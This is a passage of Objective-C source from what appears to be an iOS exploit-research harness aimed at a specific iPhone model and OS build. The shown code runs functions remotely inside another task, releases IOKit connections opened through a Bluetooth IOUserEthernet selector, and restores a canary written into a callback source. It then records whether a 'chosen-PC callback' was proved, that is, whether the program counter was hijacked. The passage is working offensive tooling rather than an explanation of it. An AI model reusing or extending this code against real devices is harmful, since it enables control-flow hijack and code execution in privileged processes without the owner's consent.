            chosenCallbackCanary.writeAttempted);
        report[@"callbackSourceImmediateRestored"] = @(
            chosenCallbackCanary.immediateRestored);
        report[@"callbackSourceFinalRestored"] = @(
            callbackSourceFinalRestored);
        report[@"callbackSourceCleanupComplete"] = @(
            callbackSourceCleanupComplete);

        if (targetTask != 0 && MACH_PORT_VALID(remoteConnection)) {
            [lifecycleTimeline addObject:
                CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
                    @"pre-connection-close", targetTask,
                    remoteConnection, observedInterfaceObject)];
        }
        NSDictionary<NSString *, id> *lifecycleSummary =
            CNDPhysicalBluetoothSelectorSummarizeLifecycleTimeline(
                lifecycleTimeline);
        report[@"lifecycleTimeline"] = lifecycleTimeline;
        report[@"lifecycleTimelineSummary"] = lifecycleSummary;
        report[@"lifecycleTimelinePhysicalRunCompleted"] = @(
            lifecycleTimeline.count > 0);
        report[@"lifecycleTimelineClaimedTransition"] =
            lifecycleSummary[@"transitionObserved"] ?: @NO;
        report[@"lifecycleTimelineTransitionCause"] =
            lifecycleSummary[@"transitionCause"] ?:
                @"no-transition-observed";

        kern_return_t connectionServiceRelease =
            MACH_PORT_VALID(targetConnectionService)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectRelease",
                    targetConnectionService, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : (targetConnectionServiceCreated ? KERN_FAILURE : KERN_SUCCESS);
        report[@"targetConnectionServiceReleaseResult"] = @(
            connectionServiceRelease);

        kern_return_t connectionClose = MACH_PORT_VALID(remoteConnection)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOServiceClose",
                    remoteConnection, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : (remoteConnectionCreated ? KERN_FAILURE : KERN_SUCCESS);
        report[@"remoteConnectionCloseResult"] = @(connectionClose);

        BOOL interfaceRemovalVerified = !selectorCallAttempted;
        NSArray<NSDictionary<NSString *, id> *> *interfacesAfterClose = @[];
        NSArray<NSDictionary<NSString *, id> *> *remainingCandidates = @[];
        if (selectorCallAttempted && connectionClose == KERN_SUCCESS) {
            for (unsigned int poll = 0;
                 poll < CND_BT_SELECTOR_CLEANUP_POLLS; poll++) {
                interfacesAfterClose =
                    CNDPhysicalBluetoothSelectorInterfaces();
                remainingCandidates =
                    CNDPhysicalBluetoothSelectorNewPrefixedInterfaces(
                        beforeIDs, interfacesAfterClose, nil);
                NSSet<NSString *> *currentIDs =
                    CNDPhysicalBluetoothSelectorRegistryIDs(
                        interfacesAfterClose);
                BOOL exactGone = createdRegistryID.length > 0
                    ? ![currentIDs containsObject:createdRegistryID]
                    : remainingCandidates.count == 0;
                if (exactGone && remainingCandidates.count == 0) {
                    interfaceRemovalVerified = YES;
                    break;
                }
                if (poll + 1 < CND_BT_SELECTOR_CLEANUP_POLLS) {
                    usleep(CND_BT_SELECTOR_POLL_US);
                }
            }
        }
        report[@"interfacesAfterConnectionClose"] = interfacesAfterClose;
        report[@"remainingCreatedInterfaceCandidates"] = remainingCandidates;
        report[@"createdInterfaceRemoved"] = @(
            createdRegistryID.length > 0 && interfaceRemovalVerified);
        report[@"interfaceCleanupVerified"] = @(interfaceRemovalVerified);

        kern_return_t serviceRelease = MACH_PORT_VALID(remoteService)
            ? (sessionInitialized && remote_call_current_success()
                ? (kern_return_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "IOObjectRelease",
                    remoteService, 0, 0, 0, 0, 0, 0, 0)
                : KERN_FAILURE)
            : KERN_SUCCESS;
        report[@"remoteServiceReleaseResult"] = @(serviceRelease);

        int64_t scratchUnmap = remoteScratch && remoteScratch != UINT64_MAX
            ? (sessionInitialized && remote_call_current_success()
                ? (int64_t)do_remote_call_stable(
                    CND_BT_BROKER_CALL_TIMEOUT_MS, "munmap",
                    remoteScratch, PAGE_SIZE, 0, 0, 0, 0, 0, 0)
                : -1)
            : 0;
        report[@"remoteScratchUnmapResult"] = @(scratchUnmap);

        int destroyResult = sessionInitialized || remote_call_has_local_state()
            ? destroy_remote_call() : 0;
        BOOL remoteSessionClosed = !remote_call_has_local_state();
        report[@"remoteCallDestroyResult"] = @(destroyResult);
        report[@"remoteSessionClosed"] = @(remoteSessionClosed);
        report[@"callerPIDAtCompletion"] = @(getpid());
        report[@"callerIdentityStable"] = @(getpid() == callerPID);

        BOOL effectProved =
            selectorDispatched &&
            [report[@"selectorResult"] intValue] == KERN_SUCCESS &&
            ![report[@"controllerCookie"] isEqualToString:
                CNDPhysicalBluetoothBrokerHex(0)] &&
            [report[@"selectorStackArgumentABIVerified"] boolValue] &&
            [report[@"interfaceCreationObserved"] boolValue];
        BOOL callbackObservationCleanupComplete =
            ![report[@"createdInterfaceObservationAttempted"] boolValue] ||
            [report[@"createdInterfaceObservationServiceReleased"] boolValue];
        report[@"createdInterfaceObservationCleanupComplete"] = @(
            callbackObservationCleanupComplete);
        BOOL cleanupComplete =
            connectionServiceRelease == KERN_SUCCESS &&
            connectionClose == KERN_SUCCESS && interfaceRemovalVerified &&
            serviceRelease == KERN_SUCCESS && scratchUnmap == 0 &&
            destroyResult == 0 && remoteSessionClosed &&
            callbackSourceCleanupComplete &&
            callbackObservationCleanupComplete &&
            (![report[@"callbackConsumptionAttempted"] boolValue] ||
                [report[@"callbackConsumptionCleanupComplete"] boolValue]) &&
            getpid() == callerPID;
        BOOL lifecycleProved = effectProved && cleanupComplete;
        BOOL chosenCallbackSourceProved =
            chosenCallbackCanary.snapshotCaptured &&
            chosenCallbackCanary.armed &&
            chosenCallbackCanary.immediateRestored &&
            callbackSourceFinalRestored &&
            [report[@"callbackSourceProducerExact"] boolValue] &&
            [report[@"callbackSourceChosenInstructionsExact"] boolValue];
        BOOL chosenCallbackProved = lifecycleProved &&
            chosenCallbackSourceProved &&
            [report[@"createdInterfaceExpectedCheckMultiObserved"] boolValue];
        BOOL chosenCallbackConsumptionProved = chosenCallbackProved &&
            [report[@"callbackConsumptionProved"] boolValue];
        report[@"selectorZeroInterfaceCreationProved"] = @(effectProved);
        report[@"cleanupComplete"] = @(cleanupComplete);
        report[@"bluetoothIOUserEthernetSelectorZeroLifecycleProved"] = @(
            lifecycleProved);
        report[@"bluetoothIOUserEthernetSelectorZeroStockCallbackLifecycleProved"] = @NO;
        report[@"bluetoothIOUserEthernetSelectorZeroStockCallbackConsumptionLifecycleProved"] = @NO;
        report[@"bluetoothIOUserEthernetSelectorZeroChosenPCSourceProved"] = @(
            chosenCallbackSourceProved);
        report[@"bluetoothIOUserEthernetSelectorZeroChosenPCCallbackLifecycleProved"] = @(
            chosenCallbackProved);
        report[@"bluetoothIOUserEthernetSelectorZeroChosenPCCallbackConsumptionLifecycleProved"] = @(
            chosenCallbackConsumptionProved);
        if (chosenCallbackConsumptionProved) {
            report[@"evidenceClass"] = @"physical-proved";
            report[@"result"] =
                @"physical-bluetooth-iouserethernet-selector-zero-chosen-pc-callback-consumption-lifecycle-proved";
            report[@"failureStage"] = @"";
        } else {
            report[@"evidenceClass"] = @"physical-negative";
            if (bootstrapLivenessFailure) {
                report[@"result"] = cleanupComplete
                    ? @"failed-remotecall-bootstrap-liveness"
                    : @"failed-remotecall-bootstrap-liveness-cleanup";
            } else if (chosenCallbackProved &&
                ![report[@"callbackConsumptionProved"] boolValue]) {
                report[@"result"] =
                    [report[@"callbackConsumptionCleanupComplete"] boolValue]
                    ? @"failed-bluetooth-iouserethernet-chosen-pc-callback-consumption"
                    : @"failed-bluetooth-iouserethernet-chosen-pc-callback-consumption-cleanup";
            } else if (lifecycleProved && chosenCallbackSourceProved &&
                ![report[@"createdInterfaceExpectedCheckMultiObserved"]
                    boolValue]) {
                report[@"result"] =
                    @"failed-bluetooth-iouserethernet-chosen-pc-callback-observation";
            } else if (!callbackSourceCleanupComplete) {
                report[@"result"] =
                    @"failed-bluetooth-iouserethernet-chosen-pc-source-cleanup";
            } else {
                report[@"result"] = cleanupComplete
                    ? @"failed-bluetooth-iouserethernet-selector-zero"
                    : @"failed-bluetooth-iouserethernet-selector-zero-cleanup";
            }
            report[@"failureStage"] = failureStage ?: @"unknown";
        }
    }

    CFRelease(serialized);
    CNDPhysicalBluetoothSelectorPersist(report);
    return [report copy];
}

BOOL CNDPhysicalBluetoothIOUserEthernetSelectorProbeIsSupported(
    NSString * _Nullable * _Nullable reasonOut)
{
    NSString *reason = nil;
    BOOL supported =
        CNDPhysicalBluetoothIOUserEthernetBrokerProbeIsSupported(&reason);
    if (reasonOut) {
        *reasonOut = supported
            ? @"Exact physical iPhone17,2 / 23A341 selector-0 target matched."
            : reason;
    }
    return supported;
}

BOOL CNDPhysicalBluetoothIOUserEthernetSelectorProbeIsRunning(void)
{
    return __sync_fetch_and_add(
        &gCNDPhysicalBluetoothSelectorProbeRunning, 0) != 0;
}

void CNDPhysicalBluetoothIOUserEthernetSelectorProbeRun(
    CNDPhysicalBluetoothIOUserEthernetSelectorProbeCompletion completion)
{
    if (!__sync_bool_compare_and_swap(
            &gCNDPhysicalBluetoothSelectorProbeRunning, 0, 1)) {
        NSDictionary *report = @{
            @"schema": @CND_BT_SELECTOR_SCHEMA,
            @"schemaVersion": @11,
            @"evidenceClass": @"not-run",
            @"result": @"refused-already-running",
        };
        if (completion) completion(report);
        return;
    }

    dispatch_async(dispatch_get_global_queue(
        QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            NSDictionary<NSString *, id> *report =
                CNDPhysicalBluetoothIOUserEthernetSelectorProbeRunOnce();
            __sync_lock_release(&gCNDPhysicalBluetoothSelectorProbeRunning);
            if (completion) {
                dispatch_async(dispatch_get_main_queue(), ^{
                    completion(report);
                });
            }
        }
    });
}
